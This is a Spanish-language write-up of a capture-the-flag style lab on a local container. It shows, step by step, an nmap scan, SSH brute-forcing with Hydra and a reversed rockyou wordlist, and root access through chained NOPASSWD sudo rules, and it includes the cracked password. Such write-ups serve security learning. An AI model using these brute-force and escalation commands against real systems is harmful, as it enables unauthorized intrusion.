
**IP objetivo:** `172.17.0.2`

## 1. Reconocimiento (Nmap)

Se realiza un escaneo de puertos con el fin de identificar los servicios activos y disponibles:

**Comando:**

```bash
sudo nmap -T5 -sS -p- 172.17.0.2
```

**Salida:**

```
[sudo] contraseña para eyeslight: 
Starting Nmap 7.991 ( https://nmap.org ) at 2026-09-28 14:10 -0600
Nmap scan report for 172.17.0.2
Host is up (0.0000020s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 5E:3C:72:68:7D:8E (Unknown)
```

Se identifican dos servicios activos: un sitio web (puerto 80) y SSH (puerto 22), aunque en este punto no se cuenta con credenciales para acceder.

## 2. Enumeración web

Al visitar la página web se encuentra lo siguiente:

![pagina_tails](pagina_tails.png)

Se observa únicamente el texto "tails", sin ningún otro elemento relevante. Este detalle sugiere que `tails` podría corresponder al nombre de un usuario válido del sistema.

## 3. Preparación de diccionario personalizado

Partiendo de la hipótesis de que `tails` es un usuario válido, se plantea un ataque de fuerza bruta contra SSH. Sin embargo, un ataque directo con `rockyou.txt` en su orden original resulta demasiado lento. Dado que el nombre "tails" remite a un contexto poco convencional, se opta por invertir el orden del diccionario, priorizando así las contraseñas menos comunes que normalmente aparecen al final del archivo:

**Comando:**

```bash
tac /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt > invertido.txt
sed -i 's/ //g' invertido.txt
cp invertido.txt /home
```

> [!info]
> - `tac` invierte el orden de las líneas del archivo (lo lee de abajo hacia arriba), generando `invertido.txt` con las contraseñas en orden inverso.
> - `sed -i 's/ //g'` elimina cualquier espacio en blanco dentro del archivo, evitando errores de formato al usarlo como diccionario.
> - `cp invertido.txt /home` copia el diccionario resultante al directorio `/home`, dejándolo accesible para la siguiente fase.

## 4. Fuerza bruta SSH (Hydra)

Con el diccionario invertido, se ataca el servicio SSH usando el usuario `tails`:

**Comando:**

```bash
hydra -l tails -P /home/<user>/invertido.txt ssh://172.17.0.2
```

**Salida:**

```
Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-09-28 15:12:57
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[WARNING] Restorefile (you have 10 seconds to abort... (use option -I to skip waiting)) from a previous session found, to prevent overwriting, ./hydra.restore
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344385 login tries (l:1/p:14344385), ~896525 tries per task
[DATA] attacking ssh://172.17.0.2:22/
[22][ssh] host: 172.17.0.2   login: tails   password: <spoiler>
1 of 1 target successfully completed, 1 valid password found
[WARNING] Writing restore file because 1 final worker threads did not complete until end.
[ERROR] 1 target did not resolve or could not be connected
[ERROR] 0 target did not complete
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-09-28 15:13:35
```

<details> <summary>Mostrar contraseña</summary>

```
3117548331
```

</details>

## 5. Acceso SSH

Con las credenciales obtenidas, se establece la conexión:

**Comando y salida:**

```
ssh tails@172.17.0.2
tails@172.17.0.2's password: 
Welcome to Ubuntu 24.04.1 LTS (GNU/Linux 7.2.6-arch2-1 x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.
Last login: Mon Sep 28 21:29:50 2026 from 172.17.0.1
tails@82477f2e2dd5:~$
```

## 6. Escalada de privilegios

Una vez dentro del sistema, se confirma que no se cuenta con privilegios de root, por lo que se revisan los permisos sudo asignados al usuario:

**Comando:**

```bash
sudo -l
```

**Salida:**

```
User tails may run the following commands on 82477f2e2dd5:
    (sonic) NOPASSWD: ALL
```

Se observa que `tails` puede ejecutar cualquier comando como el usuario `sonic`, sin necesidad de contraseña. Se aprovecha este permiso para cambiar a dicha cuenta:

**Comando:**

```bash
sudo -u sonic /bin/bash
```

> [!info]
Este comando ejecuta una shell de Bash con los privilegios del usuario `sonic`, aprovechando el permiso `NOPASSWD` configurado en `sudoers`.

Ya como `sonic`, se repite la misma comprobación de privilegios y se encuentra la misma configuración permisiva, esta vez habilitando la transición hacia `root`:

**Comando:**

```bash
sudo -u root /bin/bash
```

De la misma forma que en el paso anterior, este comando abre una shell como `root`, aprovechando nuevamente un permiso `NOPASSWD` mal configurado, esta vez asignado a la cuenta de `sonic`.

**Salida:**

```
tails@82477f2e2dd5:~$ sudo -u sonic /bin/bash
sonic@82477f2e2dd5:/home/tails$ sudo -u root /bin/bash
root@82477f2e2dd5:/home/tails# whoami
root
```

## 7. Contexto de la vulnerabilidad

La cadena de explotación combina dos debilidades independientes. Primero, una pista visible en la página web permitió inferir el nombre de un usuario válido, y dado que su contraseña no se encontraba en las primeras entradas de un diccionario convencional, invertir el orden del wordlist resultó efectivo para acelerar el ataque de fuerza bruta. Segundo, y de mayor impacto, una configuración de `sudoers` en cadena —donde `tails` podía ejecutar cualquier comando como `sonic` sin contraseña, y `sonic` a su vez podía hacer lo mismo como `root`— permitió escalar privilegios de forma directa hasta obtener control total del sistema, sin necesidad de explotar ninguna vulnerabilidad de software.